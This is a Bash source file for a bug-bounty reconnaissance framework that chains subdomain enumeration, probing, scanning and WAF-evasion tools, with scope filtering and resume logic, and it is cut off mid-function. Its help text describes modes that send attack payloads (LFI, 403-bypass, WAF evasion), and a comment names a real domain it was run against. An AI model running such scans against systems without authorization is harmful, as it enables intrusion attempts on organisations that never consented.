#!/usr/bin/env bash
export PATH="$HOME/.local/bin:$HOME/go/bin:$PATH"
# ============================================================================
#  ZERIDIAN — Authorized Reconnaissance Framework
#  Usage: ./zrdn <domain> [-o outdir] [-t threads] [-m mode]
#  Modes: quick | full | passive | active  (default: full)
# ============================================================================
set -uo pipefail

# ----------------------------------------------------------------------------
# COLORS / LOGGING
# ----------------------------------------------------------------------------
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; BLUE='\033[0;34m'
CYAN='\033[0;36m'; MAGENTA='\033[0;35m'; BOLD='\033[1m'; NC='\033[0m'
LOGFILE=""
# Set by run_phase to the phase currently executing (js_endpoints, ports, …).
# Empty until the first phase starts; every reader must use ${CURRENT_PHASE:-}.
CURRENT_PHASE=""
log()  { echo -e "${CYAN}[$(date +%H:%M:%S)]${NC} $*"; }
info() { echo -e "${GREEN}[+]${NC} $*"; }
warn() { echo -e "${YELLOW}[!]${NC} $*"; }
err()  { echo -e "${RED}[-]${NC} $*"; }
banner(){
echo -e "${CYAN}${BOLD}"
cat << 'EOF'
  ╔══════════════════════════════════════════════════════════════════════════╗
  ║                                                                          ║
  ║     ███████╗ ███████╗ ██████╗  ██╗ ██████╗  ██╗  █████╗  ███╗   ██╗      ║
  ║     ╚══███╔╝ ██╔════╝ ██╔══██╗ ██║ ██╔══██╗ ██║ ██╔══██╗ ████╗  ██║      ║
  ║       ███╔╝  █████╗   ██████╔╝ ██║ ██║  ██║ ██║ ███████║ ██╔██╗ ██║      ║
  ║      ███╔╝   ██╔══╝   ██╔══██╗ ██║ ██║  ██║ ██║ ██╔══██║ ██║╚██╗██║      ║
  ║     ███████╗ ███████╗ ██║  ██║ ██║ ██████╔╝ ██║ ██║  ██║ ██║ ╚████║      ║
  ║     ╚══════╝ ╚══════╝ ╚═╝  ╚═╝ ╚═╝ ╚═════╝  ╚═╝ ╚═╝  ╚═╝ ╚═╝  ╚═══╝      ║
  ║                                                                          ║
  ║                   AUTHORIZED RECONNAISSANCE FRAMEWORK                    ║
  ║             by ADITYA-CoDE101  ·  github.com/ADITYA-CoDE101              ║
  ╚══════════════════════════════════════════════════════════════════════════╝
EOF
echo -e "${NC}"
}

# ----------------------------------------------------------------------------
# ARG PARSING
# ----------------------------------------------------------------------------
TARGET=""
OUTDIR=""
THREADS=30
MODE="full"
RESUME=0
FRESH=0
INSCOPE=""
OUTSCOPE=""

while [[ $# -gt 0 ]]; do
  case "$1" in
    -o|--out) OUTDIR="$2"; shift 2;;
    -t|--threads) THREADS="$2"; shift 2;;
    -m|--mode) MODE="$2"; shift 2;;
    -r|--resume)
      # --resume [dir]  →  keep going where a previous run stopped.
      # Only treat the next argument as a directory when it actually looks
      # like one; otherwise `./recon.sh --resume example.com` would eat the
      # target as an output path and then fail with "No target domain".
      #
      # RESUME=1 must be set on BOTH branches. It used to be set only on the
      # branch without an explicit dir, so the documented
      # `--resume ./recon-2026…` form silently re-ran every phase instead of
      # resuming — it changed the output directory and nothing else.
      RESUME=1
      if [[ $# -gt 1 && "$2" != -* && ( "$2" == */* || -d "$2" ) ]]; then
        OUTDIR="$2"; shift 2
      else
        shift
      fi
      ;;
    --fresh)     FRESH=1; shift;;
    --inscope)   INSCOPE="$2"; shift 2;;
    --outscope)  OUTSCOPE="$2"; shift 2;;
    -h|--help)
      echo "Usage: zrdn <domain> [-o outdir] [-t threads] [-m quick|full|passive|active]"
      echo "          [--resume [dir]] [--fresh]"
      echo "          [--inscope file] [--outscope file]"
      echo ""
      echo "Modes (what they are allowed to send):"
      echo "  passive  3 phases   benign requests only (enum, archives, fingerprint)"
      echo "  quick    6 phases   benign requests only (adds probe, takeover, SSL, WAF)"
      echo "  active  19 phases   SENDS ATTACK PAYLOADS (nuclei, LFI, 403-bypass)"
      echo "  full    19 phases   active + WAF evasion scoring (gotestwaf/waf-bypass)"
      echo ""
      echo "  Only passive and quick are payload-free. Choose active/full only when"
      echo "  the program's rules of engagement permit active testing."
      exit 0;;
    *) TARGET="$1"; shift;;
  esac
done

[[ -z "$TARGET" ]] && { err "No target domain. Usage: $0 <domain>"; exit 1; }
TARGET=$(echo "$TARGET" | sed 's|https\?://||; s|/.*||')

# `--resume` with no directory has to FIND the previous run. The default
# output name contains a launch timestamp, so computing a fresh default here
# would always create an empty directory and resume nothing — which is exactly
# what the documented `./recon.sh <target> --resume` form used to do. Look for
# the newest `recon-*-<target>` directory in the CURRENT directory that
# actually has marker state, and only fall back to a new dir if none exists.
if [[ -z "$OUTDIR" && "$RESUME" == "1" ]]; then
  OUTDIR=$(find . -maxdepth 1 -type d -name "recon-*-$TARGET" -printf '%T@ %p\n' 2>/dev/null \
           | sort -rn | awk '{print $2}' \
           | while read -r d; do [[ -d "$d/logs/ran" ]] && { echo "$d"; break; }; done)
  if [[ -n "$OUTDIR" ]]; then
    info "Resume   : using most recent run directory $OUTDIR"
  else
    warn "Resume   : no previous run for $TARGET in $PWD — starting a new run"
  fi
fi

OUTDIR=${OUTDIR:-./recon-$(date +%Y%m%d-%H%M%S)-$TARGET}
THREADS=${THREADS:-30}
MODE=${MODE:-full}

# ----------------------------------------------------------------------------
# DIRECTORY STRUCTURE
# ----------------------------------------------------------------------------
mkdir -p "$OUTDIR"/{subdomains,live,dirs,scan,vulns,creds,ports,screenshots,logs}
LOGFILE="$OUTDIR/logs/recon.log"
RAN_DIR="$OUTDIR/logs/ran"
mkdir -p "$RAN_DIR"
# Ledger of tools that could not reach the target — rendered as its own
# report section so a zero from an unreachable host never reads as a clean
# result. A fresh run starts a fresh ledger; a RESUMED run keeps the entries
# for phases it will not re-run, otherwise --resume erases the very evidence
# it exists to carry forward.
NETERR_LOG="$OUTDIR/logs/network_errors.txt"
[[ "$RESUME" == "1" ]] || : > "$NETERR_LOG"
exec > >(tee -a "$LOGFILE") 2>&1

banner
info "Target   : $TARGET"
info "Output   : $OUTDIR"
info "Threads  : $THREADS"
info "Mode     : $MODE"
if [[ "$RESUME" == "1" ]]; then
  if [[ -d "$RAN_DIR" ]]; then
    info "Resume   : $OUTDIR ($(find "$RAN_DIR" -maxdepth 1 -name 'ran_*' 2>/dev/null | wc -l) phase(s) already complete)"
  else
    warn "Resume   : $OUTDIR has no previous state — running from scratch"
  fi
fi
echo ""

# ----------------------------------------------------------------------------
# TOOL DETECTION
# ----------------------------------------------------------------------------
declare -A TOOLS

# Some distro packages install a shell *wrapper* instead of the real binary
# (e.g. /usr/bin/amass -> sudo libpostal_data ...). Those wrappers block on a
# password prompt and would hang the whole run, so we skip them and keep
# probing known real-binary locations.
REAL_BIN_OVERRIDE=(
  "amass:/usr/lib/amass/amass"
  "nuclei:/usr/local/bin/nuclei"
)

is_usable_binary() {
  local p="$1"
  [[ -x "$p" ]] || return 1
  # A shell wrapper that shells out to sudo will hang waiting for a password.
  if head -20 "$p" 2>/dev/null | grep -qE '^\s*sudo[[:space:]]'; then
    return 1
  fi
  return 0
}

# ---------------------------------------------------------------------------
# Capability probes
# ---------------------------------------------------------------------------
# Existence is NOT proof a tool works. Real failures found on this system:
#   * /usr/bin/httpx  is Python's HTTP client, not ProjectDiscovery's — it has
#     no -l flag, so Phase 2 produced zero output while reporting "installed".
#   * dirsearch dies with ModuleNotFoundError: defusedxml.
#   * /usr/bin/amass   is a sudo wrapper that blocks on a password prompt.
#
# Each entry is "<probe args>|<regex that must appear in the output>".
# A tool passes when the marker matches AND none of the failure signatures
# appear. Note the exit code is deliberately NOT part of the verdict: masscan
# prints a perfectly valid version banner and still exits 1.
declare -A TOOL_PROBE=(
  [amass]="-version|v[0-9]+\.[0-9]+"
  [subfinder]="-version|version"
  [dnsx]="-version|version"
  [httpx]="-version|version"
  [nuclei]="-version|version"
  [nmap]="--version|nmap version"
  [gobuster]="-h|gobuster"
  [ffuf]="-V|ffuf version"
  [dirsearch]="--version|dirsearch v?[0-9]+\.[0-9]+"
  [dig]="-v|dig"
  [curl]="--version|curl"
  [jq]="-V|jq-"
  [masscan]="--version|masscan version"
  [whatweb]="--version|whatweb version"
  [wafw00f]="-h|wafw00f"
  [nikto]="-Version|nikto"
  [sslscan]="--version|[0-9]+\.[0-9]+\.[0-9]+"
  [theHarvester]="-h|theharvester"
  [recon-ng]="-h|recon-ng"
  [assetfinder]="-h|assetfinder"
  [naabu]="-version|version"
  [katana]="-version|version"
  [gau]="-version|version"
  [uncover]="-version|version"
  [trufflehog]="--version|trufflehog [0-9]+\.[0-9]+"
  # gitleaks prints ONLY the bare version string ("1.25.1") — no tool name and
  # no word "version" — so a marker of `version` matched nothing and a working
  # tool read as BROKEN.
  [gitleaks]="--version|[0-9]+\.[0-9]+\.[0-9]+"
  [nomore403]="-h|bypass 40X codes"
  [hakoriginfinder]="-h|levenshtein"
  [cf-hero]="-h|Unmask the origin IPs"
  [gotestwaf]="-h|GoTestWAF is a tool"
  [oralyzer]="--help|Open Redirect"
  [waf-bypass]="--help|--host="
  # --- added with the Phase 18/19 + wayback work -------------------------
  # Every marker below was captured by actually running the flag on this box;
  # a guessed marker silently marks a working tool as BROKEN (and a wrong one
  # marks a broken tool as fine), so they are never written blind.
  [gowitness]="--help|gowitness"
  [shuffledns]="-h|shuffleDNS"
  [alterx]="-h|subdomain wordlist generator"
  [gospider]="-h|Fast web spider"
  # hakrawler has NO help flag: `-h` is a string flag for custom headers, so it
  # errors with "flag needs an argument". That is fine — verify_tool judges the
  # printed usage text, not the exit code. But Go's flag package writes
  # `Usage of <os.Args[0]>:` and we invoke the binary by absolute path, so the
  # line reads `Usage of /home/dell/go/bin/hakrawler:`. Anchoring on the bare
  # name made this probe fail while a perfectly good binary sat on disk.
  [hakrawler]="-h|Usage of .*hakrawler"
  [waymore]="-h|waymore"
  [cloud_enum]="-h|cloud_enum"
  [ksubdomain]="-h|ksubdomain"
  [linkfinder]="-h|LinkFinder"
  [secretfinder]="-h|SecretFinder"
  # Binary name is lowercase `s3scanner` (the module path is lowercase too —
  # `go install github.com/sa7mon/S3Scanner` fails on the case mismatch).
  [s3scanner]="-h|scanner"
)

# Universal signatures of a tool that is present but not functional.
FAILURE_SIGNATURES='Traceback \(most recent call last\)|No such option|unrecognized option|Incorrect Usage|No help topic|ModuleNotFoundError|command not found'

# Signatures of a tool that FAILED at runtime, as opposed to one that merely
# exited non-zero. Kept separate from FAILURE_SIGNATURES above: that set is for
# capability probes (wrong binary / wrong flags), this one is for the live run
# (crashes, missing assets, unhandled errors).
RUN_FAILURE_SIGNATURES='Traceback \(most recent call last\)|panic:|fatal error:|fatal: |cannot open|no such file or directory|ModuleNotFoundError|command not found|segmentation fault|Aborted|Killed|AssertionError|Unhandled'

# Signatures of a tool that could not REACH the target — a connectivity
# failure, as opposed to a crash (RUN_FAILURE_SIGNATURES) or a genuine "found
# nothing".
#
# WHY THIS IS A SEPARATE SET: the distinction decides between two opposite
# readings of the same zero. A tool exiting non-zero with no matching
# signature is recorded as "treated as no results", which is correct for
# grep-style filters and for gotestwaf when it finds no WAF. But a tool that
# could not open a socket ALSO exits non-zero, and reading its empty output
# as "the target is clean" inverts the truth — the target was never asked.
#
# OBSERVED CASE (full run, 2026-11-17, kccitm.edu.in): oralyzer emitted
# ReadTimeoutError on every single request and gotestwaf reported a baseline
# status of 522 (Cloudflare refusing to answer). Both rendered as "treated as
# no results", so two phases reported clean zeros they had no basis for.
# nuclei separately died after 2860 of 7741 requests errored — a 37% failure
# rate that no line in the report mentioned.
#
# Patterns are deliberately PHRASE-LEVEL, never bare words: `timeout`, `EOF`,
# `failed` or `refused` alone would match ordinary tool output and cry wolf
# on every run. Checked BEFORE RUN_FAILURE_SIGNATURES because a Python tool
# dying of ConnectionError prints both a traceback and the connection error,
# and the second line is the actual reason there is no data.
RUN_NETWORK_SIGNATURES='could not resolve host|unable to resolve host|name or service not known|no such host|temporary failure in name resolution|getaddrinfo|connection refused|connection timed out|connect to .* timed out|no route to host|network is unreachable|unable to connect|could not connect|failed to connect|NewConnectionError|Failed to establish a new connection|Max retries exceeded|ConnectionError|dial tcp|i/o timeout|connection reset by peer|broken pipe|unexpected EOF|TLS handshake timeout|Read timed out|ReadTimeoutError|ConnectTimeoutError|context deadline exceeded'

# verify_tool <name> <candidate-path> -> 0 if the binary really behaves like <name>
verify_tool() {
  local name="$1" p="$2" spec="${TOOL_PROBE[$1]:-}"
  [[ -z "$spec" ]] && return 0          # no probe defined: existence is enough

  local args="${spec%%|*}" marker="${spec#*|}"
  local out
  out=$(timeout 20 "$p" $args 2>&1)

  grep -qiE -- "$FAILURE_SIGNATURES" <<<"$out" && return 1
  # `--` is mandatory: a marker may itself begin with a dash. waf-bypass's
  # marker is `--host=`, and without the terminator grep parses it as one of
  # ITS OWN options ("unrecognized option"), so the probe failed even though
  # the tool printed a perfectly good help text.
  grep -qiE -- "$marker" <<<"$out" || return 1
  return 0
}

check_tool() {
  local name="$1" path="$2"
  local candidate=""

  # 1) Prefer an explicit known-good location for tools with broken wrappers.
  local entry real
  for entry in "${REAL_BIN_OVERRIDE[@]}"; do
    [[ "${entry%%:*}" == "$name" ]] || continue
    real="${entry#*:}"
    if is_usable_binary "$real"; then candidate="$real"; break; fi
  done

  # 2) `go install` binaries. This must beat the PATH lookup below, not trail
  #    it. Real collision found on this box: ProjectDiscovery's prober was
  #    installed to $GOBIN/httpx while Debian's `python3-httpx` package owns
  #    /usr/bin/httpx — a click CLI that takes a URL, not a target list. PATH
  #    has no $GOBIN entry, so the old ordering picked the Python one, the
  #    probe rejected it, and httpx read as BROKEN forever even though a
  #    working copy was sitting on disk. A tool you explicitly `go install`ed
  #    is a deliberate choice and outranks whatever a package manager dropped in.
  local gobin gopath
  gobin=$(go env GOBIN 2>/dev/null)
  gopath=$(go env GOPATH 2>/dev/null)
  for cand in "$gobin/$name" "$gopath/bin/$name" "$HOME/go/bin/$name"; do
    [[ -n "$cand" && "$cand" != "/$name" ]] || continue
    if is_usable_binary "$cand"; then candidate="$cand"; break; fi
  done

  # 3) Fall back to PATH lookup.
  if [[ -z "$candidate" ]] && command -v "$name" >/dev/null 2>&1; then
    local found
    found=$(command -v "$name")
    if is_usable_binary "$found"; then candidate="$found"; fi
  fi

  # 4) Fall back to a conventional install path.
  if [[ -z "$candidate" ]] && is_usable_binary "$path"; then
    candidate="$path"
  fi

  # 4) Prove it actually behaves like the tool we expect.
  if [[ -n "$candidate" ]] && verify_tool "$name" "$candidate"; then
    TOOLS[$name]="$candidate"
    return 0
  else
    TOOLS[$name]=""
    REJECTED[$name]="$candidate"
    return 1
  fi
}

REQUIRED_TOOLS=(amass subfinder dnsx httpx nuclei nmap gobuster ffuf dirsearch dig curl jq)
OPTIONAL_TOOLS=(assetfinder gau waybackurls katana gospider hakrawler naabu masscan whatweb wafw00f nikto sslscan testssl.sh gitleaks trufflehog linkfinder secretfinder theHarvester recon-ng cf-check ksubdomain shuffledns puredns alterx subscraper waymore nomore403 hakoriginfinder cf-hero gotestwaf oralyzer waf-bypass gowitness cloud_enum s3scanner)

echo -e "${BOLD}[*] Detecting installed tools...${NC}"
declare -A REJECTED   # tool -> path that was found but proved non-functional
MISSING=""
REJECTED_LIST=""
show_status() {
  local t="$1" required="$2"
  # ${TOOLS[$t]:-} — the `:-` is required under `set -u`; a bare expansion of
  # an associative-array key that was never assigned aborts the script.
  if [[ -n "${TOOLS[$t]:-}" ]]; then
    printf "  ${GREEN}✓${NC} %-15s %s\n" "$t" "${TOOLS[$t]}"
  elif [[ -n "${REJECTED[$t]:-}" ]]; then
    # Found a binary with this name, but probing showed it is the wrong/broken
    # tool. This is the case that silently produced 0 results before.
    printf "  ${RED}✗${NC} %-15s BROKEN (%s)\n" "$t" "${REJECTED[$t]}"
    [[ "$required" == "1" ]] && REJECTED_LIST="$REJECTED_LIST $t"
  else
    if [[ "$required" == "1" ]]; then
      printf "  ${RED}✗${NC} %-15s MISSING\n" "$t"
      MISSING="$MISSING $t"
    else
      printf "  ${YELLOW}~${NC} %-15s (optional, not installed)\n" "$t"
    fi
  fi
}
# Each tool must be *resolved* (check_tool) before it can be *displayed*
# (show_status) — check_tool is what populates TOOLS/REJECTED.
for t in "${REQUIRED_TOOLS[@]}"; do check_tool "$t" "/usr/local/bin/$t"; show_status "$t" 1; done
for t in "${OPTIONAL_TOOLS[@]}"; do check_tool "$t" "/usr/local/bin/$t"; show_status "$t" 0; done
echo ""

PROBLEM_TOOLS="$MISSING$REJECTED_LIST"
if [[ -n "$PROBLEM_TOOLS" ]]; then
  warn "Unusable tools:$PROBLEM_TOOLS"
  [[ -n "$MISSING" ]]      && warn "  install dnsx : go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest"
  [[ -n "$MISSING" ]]      && warn "  install naabu: go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest"
  [[ -n "$REJECTED_LIST" ]] && warn "  these are installed but NOT the expected tool (wrong package / broken deps)."
  read -rp "Continue anyway? [y/N] " c
  [[ "$c" != "y" && "$c" != "Y" ]] && exit 1
fi

# ----------------------------------------------------------------------------
# WORDLIST DETECTION
# ----------------------------------------------------------------------------
find_wordlist() {
  local candidates=(
    "/usr/share/seclists/Discovery/Web-Content/common.txt"
    "/usr/share/wordlists/dirb/common.txt"
    "/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt"
    "/usr/share/wordlists/dirbuster/directory-list-2.3-small.txt"
    "/usr/share/seclists/Discovery/Web-Content/big.txt"
  )
  for c in "${candidates[@]}"; do
    [[ -f "$c" ]] && { echo "$c"; return 0; }
  done
  echo ""
}

find_api_wordlist() {
  local candidates=(
    "/usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt"
    "/usr/share/seclists/Discovery/Web-Content/common-api-endpoints-mazen160.txt"
    "/usr/share/seclists/Discovery/Web-Content/api/objects.txt"
  )
  for c in "${candidates[@]}"; do
    [[ -f "$c" ]] && { echo "$c"; return 0; }
  done
  echo ""
}

WL=$(find_wordlist)
WL_API=$(find_api_wordlist)
info "Content wordlist : ${WL:-none found}"
info "API wordlist     : ${WL_API:-none found}"

# ----------------------------------------------------------------------------
# HELPERS
# ----------------------------------------------------------------------------
# count_lines <file> — safe line count that never errors and never prints
# shell diagnostics. `wc -l < missing` writes an "ambiguous redirect" error
# straight to the terminal (and to stderr inside $( )), so guard on existence.
#
# COUNTS RECORDS, NOT NEWLINE CHARACTERS. `wc -l` counts \n bytes, so a file
# written by a single `printf` with no trailing newline reports 0 — which is
# exactly how a real wafw00f detection (scan/waf.txt, 270 bytes, no final \n)
# came back as "WAF present | 0" in REPORT.md. awk's NR counts records
# correctly either way, and a genuinely empty file still yields 0.
count_lines() {
  local f="$1"
  if [[ -f "$f" ]]; then awk 'END { print NR + 0 }' "$f"; else echo 0; fi
}

# first_col <file> — safe awk on column 1; missing file yields empty output
# instead of "awk: fatal: cannot open file". Always exits 0 so a caller in a
# pipeline never inherits a false failure status.
first_col() {
  if [[ -f "$1" ]]; then awk '{print $1}' "$1"; fi
  return 0
}

# last_col <file> — safe awk on the final column
last_col() {
  if [[ -f "$1" ]]; then awk '{print $NF}' "$1"; fi
  return 0
}

# ---------------------------------------------------------------------------
# Phase run tracking
# ---------------------------------------------------------------------------
# The complete key list, in execution/report order. Every phase that has a
# row in REPORT.md must appear here: the report uses it to name phases the
# chosen MODE never invoked (those have no marker, so no other loop can see
# them). Keep in sync when adding a phase.
ALL_PHASE_KEYS=(
  subdomains probe takeover urls secrets dirs ports ssl waf fingerprint
  nuclei js_secrets js_endpoints params bypass403 origin_ip open_redirect
  cloud_buckets screenshots
)

# Without this, REPORT.md reported "Vulnerabilities: 0" for phases that never
# executed (quick/passive modes skip them). A reader could reasonably conclude
# "the target is clean" when nuclei was never run at all. That is worse than
# an empty cell — it is a false negative presented as a finding.
#
# phase_done <name>  — mark a phase as actually executed
# phase_stat <name>  — emit "ran: N" or "skipped" for the report table
# RAN_DIR is assigned in the directory-structure block near the top of the
# script, BEFORE any function is defined. It must NOT be re-declared here:
# a plain `RAN_DIR=""` in this block would execute after that assignment and
# silently wipe it, leaving every phase_done() call a no-op (which is exactly
# what happened on the first attempt).

phase_done() {
  [[ -n "$RAN_DIR" ]] && printf 'ran\n' > "$RAN_DIR/ran_$1"
  return 0
}

# phase_skip <name> [reason] — record that the phase was INVOKED but did not
# produce a result (tool missing, template dir empty, mode excludes it…).
#
# This exists because phase_done() alone could not distinguish "ran and found
# nothing" from "never got to run". Both left an empty marker, so a missing
# `oralyzer` rendered in REPORT.md as "Open redirect findings | 0" — a number,
# which the report's own preamble defines as "the phase genuinely ran". A
# skipped phase reported as 0 is a false negative dressed as a clean result.
# Writing the reason into the marker keeps the exact cause auditable later.
phase_skip() {
  [[ -n "$RAN_DIR" ]] && printf 'skipped:%s\n' "${2:-unavailable}" > "$RAN_DIR/ran_$1"
  return 0
}

phase_stat() {
  local name="$1" file="$2" state
  if [[ -z "$RAN_DIR" || ! -f "$RAN_DIR/ran_$name" ]]; then
    echo "skipped"
    return 0
  fi
  state=$(head -n1 "$RAN_DIR/ran_$name" 2>/dev/null)
  case "$state" in
    # A marker that says "skipped:<reason>" must never render as a number.
    skipped:*)
      echo "skipped"
      return 0
      ;;
  esac
  count_lines "$file"
}

# phase_skip_reason <name> — echo the recorded reason, or nothing. Used by the
# report to list *why* a phase produced no result instead of leaving a bare 0.
phase_skip_reason() {
  local name="$1" state
  [[ -n "$RAN_DIR" && -f "$RAN_DIR/ran_$name" ]] || return 0
  state=$(head -n1 "$RAN_DIR/ran_$name" 2>/dev/null)
  case "$state" in
    skipped:*) echo "${state#skipped:}" ;;
  esac
  return 0
}

# ============================================================================
#  RESUME — pick up where an interrupted run stopped
# ============================================================================
# phase_done() already writes exactly one marker per completed phase into
# $RAN_DIR. That marker file IS the persistence layer: no database, no JSON
# state file, nothing to corrupt. A resumed run simply refuses to call a phase
# whose marker already exists.
#
# run_phase <function-name>
#   The marker key is DERIVED from the function name (phase_js_secrets ->
#   js_secrets) rather than passed separately. Every phase writes that same
#   marker name, so deriving it makes it impossible to wire a new phase up
#   with a mismatched key — pass the name once and both stay in sync.
run_phase() {
  local fn="$1" key="${1#phase_}" state
  if [[ "$RESUME" == "1" && -f "$RAN_DIR/ran_$key" ]]; then
    state=$(head -n1 "$RAN_DIR/ran_$key" 2>/dev/null)
    # Only a phase that actually COMPLETED is skipped on resume. A marker that
    # records phase_skip() means the tool/condition was missing at the time —
    # dropping it again would freeze that gap forever, and installing the tool
    # between runs is the normal reason to resume.
    if [[ "$state" != skipped:* ]]; then
      info "↻ $(printf '%-24s' "$fn") complete — skipped (resume)"
      return 0
    fi
    info "↻ $(printf '%-24s' "$fn") previously skipped (${state#skipped:}) — retrying"
  fi
  # Phase context for record_neterr. run_cmd is phase-agnostic so it can be
  # called from anywhere; this is the only place that knows which phase is
  # actually executing, and the report needs it to attribute the failure.
  # Deliberately NOT `local`: run_cmd reads it as a global.
  CURRENT_PHASE="$key"
  "$fn"
}

# clear_markers — drop every completion marker so the next run starts over.
clear_markers() {
  [[ -d "$RAN_DIR" ]] || return 0
  local n
  n=$(find "$RAN_DIR" -maxdepth 1 -name 'ran_*' 2>/dev/null | wc -l)
  rm -f "$RAN_DIR"/ran_*
  [[ "$n" -gt 0 ]] && info "Fresh start: cleared $n completion marker(s)"
  return 0
}

# ============================================================================
#  SCOPE FILTERING — stay inside the program's rules of engagement
# ============================================================================
# Enumeration tools (subfinder/amass/gau) will happily hand back hosts that
# belong to somebody else, and every downstream phase then probes them. On a
# bug-bounty program that is how an account gets suspended, so the filter has
# to sit between ENUMERATION and any request we make.
#
# Semantics, chosen deliberately:
#   * an EXCLUSION always beats an inclusion (a host in both lists is dropped)
#   * with no --inscope file supplied, nothing is filtered — every existing
#     invocation keeps behaving exactly as before
#   * "example.com" covers the apex AND every subdomain; "*.example.com" is
#     accepted and normalised to the same thing
#   * CIDR entries ("103.21.244.0/22") apply to IP literals only
#
# The matching itself lives in python3 rather than bash/awk on purpose: correct
# CIDR arithmetic needs 32-bit masks, and mawk (the default `awk` on Debian)
# has no bit-shift operator — a bash implementation silently mis-classifies
# anything across a /16 or larger.

# scope_init — validate configuration once, before any work happens.
scope_init() {
  SCOPE_ACTIVE=0
  [[ -n "$INSCOPE" || -n "$OUTSCOPE" ]] && SCOPE_ACTIVE=1
  [[ "$SCOPE_ACTIVE" == "0" ]] && return 0

  local f
  for f in "$INSCOPE" "$OUTSCOPE"; do
    [[ -z "$f" ]] && continue
    if [[ ! -f "$f" ]]; then err "Scope file not found: $f"; exit 1; fi
  done

  # Refuse to start if the target itself is out of scope — otherwise the whole
  # run silently filters down to nothing and reports "0 findings", which reads
  # as a clean target rather than a misconfiguration.
  if [[ -n "$INSCOPE" ]]; then
    local t_out
    t_out=$(printf '%s\n' "$TARGET" | scope_filter_stream 2>/dev/null)
    if [[ -z "$t_out" ]]; then
      err "Target $TARGET is OUT OF SCOPE per $INSCOPE — refusing to run."
      err "Fix the scope file, or drop --inscope to test unrestricted."
      exit 1
    fi
  fi
  info "Scope filter  : in=${INSCOPE:-<none>} out=${OUTSCOPE:-<none>}"
  return 0
}

# scope_filter_stream — read hosts/URLs on stdin, write the in-scope ones on
# stdout. Shared by scope_init (single-line check) and filter_scope (bulk).
# Args: <inscope-file> <outscope-file>
#
# The program is captured into a variable and passed with -c rather than fed
# to `python3 -` on stdin. `python3 - <<PY` reads the PROGRAM from stdin, so
# anything piped in by the caller would be swallowed as source code and python
# would see an empty host list — which made every --inscope run report the
# target itself as out of scope.
scope_filter_stream() {
  local prog
  prog=$(cat <<'PY'
import ipaddress, re, sys

inscope, outscope = sys.argv[1], sys.argv[2]

def load(path):
    """Return (domains, networks) from a scope file.

    Lines are '#'-commented, case-insensitive. Anything that parses as
    "addr/len" becomes a network; everything else is treated as a domain
    after stripping scheme, path, port and a leading '*.' wildcard.
    """
    doms, nets = set(), []
    if not path:
        return doms, nets
    try:
        with open(path) as fh:
            lines = fh.readlines()
    except OSError:
        return doms, nets
    for line in lines:
        line = line.split("#", 1)[0].strip().lower()
        if not line:
            continue
        if re.search(r"/\d{1,3}$", line):
            try:
                nets.append(ipaddress.ip_network(line, strict=False))
                continue
            except ValueError:
                pass
        line = re.sub(r"^[a-z][a-z0-9+.\-]*://", "", line)
        line = line.split("/", 1)[0].split("?", 1)[0]
        line = line.rsplit(":", 1)[0] if not line.count(":") > 1 else line
        line = re.sub(r"^\*\.?", "", line).strip(".")
        if line:
            doms.add(line)
    return doms, nets

def host_of(line):
    """URL or 'host:port' -> bare lowercase hostname."""
    s = line.strip().lower()
    s = re.sub(r"^[a-z][a-z0-9+.\-]*://", "", s)
    s = s.split("/", 1)[0].split("?", 1)[0]
    s = s.split("#", 1)[0]
    if s.count(":") == 1:                 # host:port, but leave IPv6 alone
        s = s.split(":", 1)[0]
    return s.strip(".")

def dom_ok(host, doms):
    return any(host == d or host.endswith("." + d) for d in doms)

def as_ip(host):
    try:
        return ipaddress.ip_address(host)
    except ValueError:
        return None

in_dom, in_net = load(inscope)
out_dom, out_net = load(outscope)

kept, dropped = [], []
for line in sys.stdin:
    if not line.strip():
        continue
    h = host_of(line)
    if not h:
        continue
    ip = as_ip(h)

    # 1) exclusions always win
    if dom_ok(h, out_dom) or (ip and any(ip in n for n in out_net)):
        dropped.append(line.rstrip("\n"))
        continue

    # 2) no allow-list -> keep everything (backwards compatible default)
    if in_dom or in_net:
        if ip:
            # An IP qualifies either by falling inside a listed network, or by
            # being written out literally — scope files routinely contain bare
            # IPs alongside CIDRs, and checking only networks would drop those.
            ok = ((any(ip in n for n in in_net) if in_net else False)
                  or (h in in_dom))
        else:
            ok = dom_ok(h, in_dom)
        if not ok:
            dropped.append(line.rstrip("\n"))
            continue

    kept.append(line.rstrip("\n"))

for k in kept:
    print(k)
# Diagnostics go to stderr so they never contaminate a piped host list.
print("scope: kept=%d dropped=%d" % (len(kept), len(dropped)), file=sys.stderr)
if dropped:
    print("scope dropped:", file=sys.stderr)
    for d in dropped[:10]:
        print("  - " + d, file=sys.stderr)
    if len(dropped) > 10:
        print("  ... and %d more" % (len(dropped) - 10), file=sys.stderr)
PY
)
  python3 -c "$prog" "$INSCOPE" "$OUTSCOPE"
}

# filter_scope <infile> <outfile> — bulk filter, logs what it removed.
filter_scope() {
  local inf="$1" outf="$2"
  # Fast path: no scope configured, so this is a plain copy and costs nothing.
  if [[ "$SCOPE_ACTIVE" != "1" ]]; then
    cat "$inf" > "$outf"
    return 0
  fi
  local errf="$OUTDIR/logs/scope.log"
  mkdir -p "$OUTDIR/logs"
  scope_filter_stream < "$inf" > "$outf" 2>>"$errf"
  local rc=$?
  if [[ "$rc" != "0" ]]; then
    # FAIL CLOSED. If the scope filter itself errors we do not know which hosts
    # are permissible, so continuing would mean probing possibly out-of-scope
    # hosts — the exact harm the filter exists to prevent. A transient python
    # error killing the run is a far cheaper outcome than an RoE violation.
    # Never "helpfully" fall back to running unscoped.
    err "scope filter failed (rc=$rc) — ABORTING rather than running unscoped"
    err "  details: $errf"
    err "  remove --inscope/--outscope to run without scope enforcement"
    exit 1
  fi
  grep -a 'scope: ' "$errf" | tail -1 | sed 's/^scope: /  scope: /'
  return 0
}

# curl_probe <hostlist> <outfile>
# Degraded replacement for ProjectDiscovery's httpx, used only when that tool
# is missing or broken. Produces the SAME single-line shape the rest of the
# script expects:
#
#   https://host [200] [title] [server] [ip]
#
# so first_col/last_col keep working unchanged. Difference from httpx: no
# -tech-detect (needs a full page parse) — hence the separate tech grep.
# Written to be correct-first: bounded parallelism, hard timeouts, and
# an explicit HTTPS-then-HTTP order so we prefer the secure scheme.
curl_probe() {
  local input="$1" out="$2"
  local par=$(( THREADS * 2 )); (( par > 60 )) && par=60

